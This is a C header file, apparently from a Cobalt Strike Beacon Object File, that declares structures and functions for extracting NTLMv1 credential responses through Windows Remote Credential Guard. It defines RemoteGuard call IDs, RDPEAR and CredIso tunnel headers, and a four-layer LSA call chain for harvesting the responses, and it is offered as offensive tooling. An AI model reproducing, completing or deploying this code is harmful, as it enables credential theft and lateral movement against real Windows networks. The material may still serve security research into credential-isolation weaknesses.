//dg_ntlm_extract.h - NTLM Hash Extraction via TSRemoteGuard
// 4-layer LSA call stack for Remote Credential Guard NTLMv1 extraction
#ifndef DG_NTLM_EXTRACT_H
#define DG_NTLM_EXTRACT_H

#include "beacon.h"
#include "dg_types.h"
#include "dg_buffer.h"



//remoteGuard call IDs
#define RemoteCallNtlmMinimum                       0x200
#define RemoteCallNtlmNegotiateVersion              0x200
#define RemoteCallNtlmProtectCredential             0x201
#define RemoteCallNtlmLm20GetNtlm3ChallengeResponse 0x202
#define RemoteCallNtlmCalculateNtResponse           0x203
#define RemoteCallNtlmCalculateUserSessionKeyNt     0x204
#define RemoteCallNtlmCompareCredentials            0x205
#define RemoteCallNtlmMaximum                       0x2ff
#define RemoteCallInvalid                           0xffff

//NT_CHALLENGE and NT_RESPONSE are defined in dg_types.h

//input for RemoteCallNtlmCalculateNtResponse
typedef struct _NTLM_CALC_NT_RESPONSE_INPUT {
    uint32_t CallId;
    NT_CHALLENGE* NtChallenge;
    MSV1_0_REMOTE_ENCRYPTED_SECRETS* Credential;
} NTLM_CALC_NT_RESPONSE_INPUT;

//output for RemoteCallNtlmCalculateNtResponse
typedef struct _NTLM_CALC_NT_RESPONSE_OUTPUT {
    uint32_t CallId;
    int32_t  Status;
    NT_RESPONSE NtResponse;
} NTLM_CALC_NT_RESPONSE_OUTPUT;

//credIso tunnel header
#pragma pack(push, 4)
typedef struct _NTLM_CREDISO_REMOTE_HEADER {
    uint16_t AlwaysOne;    // must be 1
    uint16_t Sequence;     // mirrored back in response
    uint32_t Reserved1;
    uint32_t Reserved2;
    uint32_t Reserved3;
} NTLM_CREDISO_REMOTE_HEADER;
#pragma pack(pop)

//rDPEAR payload header
typedef struct _RDPEAR_PAYLOAD_HEADER {
    uint32_t ProtocolMagic;   // 0x4eacc3c8
    uint32_t Length;          // body length
    uint32_t Version;         // 0
    uint32_t Reserved;        // 0
    ULONG_PTR TsPkgContext;   //context.dwUpper
} RDPEAR_PAYLOAD_HEADER;


//extract NTLMv1 response from TSCredentials using 4-layer LSA calls
//returns the 24-byte NT response
BOOL DgNtlmExtractFromTSCredentials(
    const TSCredentials* creds,
    ULONG_PTR tssspCtxHigh,    //context.dwUpper from TSSSP
    DG_BUFFER* ntResponseOut);


//layer 4: LSA TSSSP package call
BOOL DgNtlmCallPackageLayer4(
    const DG_BUFFER* input,
    DG_BUFFER* output);

//layer 3: RDPEAR wrapper
BOOL DgNtlmCallPackageLayer3(
    const DG_BUFFER* body,
    ULONG_PTR tssspCtxHigh,
    DG_BUFFER* output);

//layer 2: TSRemoteGuardInnerPacket + sealing
BOOL DgNtlmCallPackageLayer2(
    const DG_BUFFER* input,
    ULONG_PTR tssspCtxHigh,
    DG_BUFFER* output);

//layer 1: NTLM CalculateNtResponse
BOOL DgNtlmCallPackageLayer1(
    const NTLM_CALC_NT_RESPONSE_INPUT* input,
    ULONG_PTR tssspCtxHigh,
    DG_BUFFER* ntResponseOut);


//encode NtlmCredIsoRemoteInput to NDR format
BOOL DgNtlmEncodeInput(
    const NTLM_CALC_NT_RESPONSE_INPUT* input,
    DG_BUFFER* encoded);

//decode NtlmCredIsoRemoteOutput from NDR format
BOOL DgNtlmDecodeOutput(
    const DG_BUFFER* data,
    NTLM_CALC_NT_RESPONSE_OUTPUT* output);

#endif 
